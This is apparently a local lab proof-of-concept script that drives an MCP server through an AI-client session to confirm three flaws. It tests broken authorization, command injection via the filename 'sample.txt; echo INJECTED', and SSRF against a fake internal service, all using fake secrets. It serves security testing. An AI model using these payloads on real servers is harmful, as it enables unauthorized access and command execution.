"""Proofs of concept for server.py. Everything runs on this computer only.

To attack the fixed version instead: python poc.py server_fixed.py

Starts the server as alice, then calls its tools the way an AI client would.
"""
import asyncio
import sys
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

SERVER = str(Path(__file__).parent / (sys.argv[1] if len(sys.argv) > 1 else "server.py"))


class InternalService(BaseHTTPRequestHandler):
    """Stands in for an internal admin page that outsiders can't reach."""

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"FAKE-INTERNAL-TOKEN")

    def log_message(self, *args):
        pass


async def call(session, tool, **arguments):
    result = await session.call_tool(tool, arguments)
    return "".join(getattr(part, "text", "") for part in result.content)


def report(name, output, proof):
    # Compare whole lines, so an error that repeats our input can't count.
    worked = proof in output.splitlines()
    print(f"[{'VULNERABLE' if worked else 'not exploited'}] {name}")
    print(f"    output: {output.strip()!r}\n")
    return worked


async def main():
    internal = HTTPServer(("127.0.0.1", 0), InternalService)
    threading.Thread(target=internal.serve_forever, daemon=True).start()

    params = StdioServerParameters(
        command=sys.executable, args=[SERVER], env={"LAB_USER": "alice"}
    )
    async with stdio_client(params) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()

            print("Normal use, as alice")
            print("    my notes:", await call(session, "list_my_notes"))
            print("    note 1:  ", await call(session, "get_note", note_id=1))
            print("    lines:   ", await call(session, "count_lines", filename="sample.txt"))

            results = [
                report(
                    "Broken authorization: alice reads bob's note",
                    await call(session, "get_note", note_id=2),
                    "FAKE-SECRET: bob's private note",
                ),
                report(
                    "Command injection: a second command runs",
                    await call(session, "count_lines", filename="sample.txt; echo INJECTED"),
                    "INJECTED",
                ),
                report(
                    "SSRF: the server fetches an internal page",
                    await call(session, "fetch_url", url=f"http://127.0.0.1:{internal.server_port}/"),
                    "FAKE-INTERNAL-TOKEN",
                ),
            ]
    internal.shutdown()
    print(f"{sum(results)} of {len(results)} vulnerabilities confirmed")


asyncio.run(main())
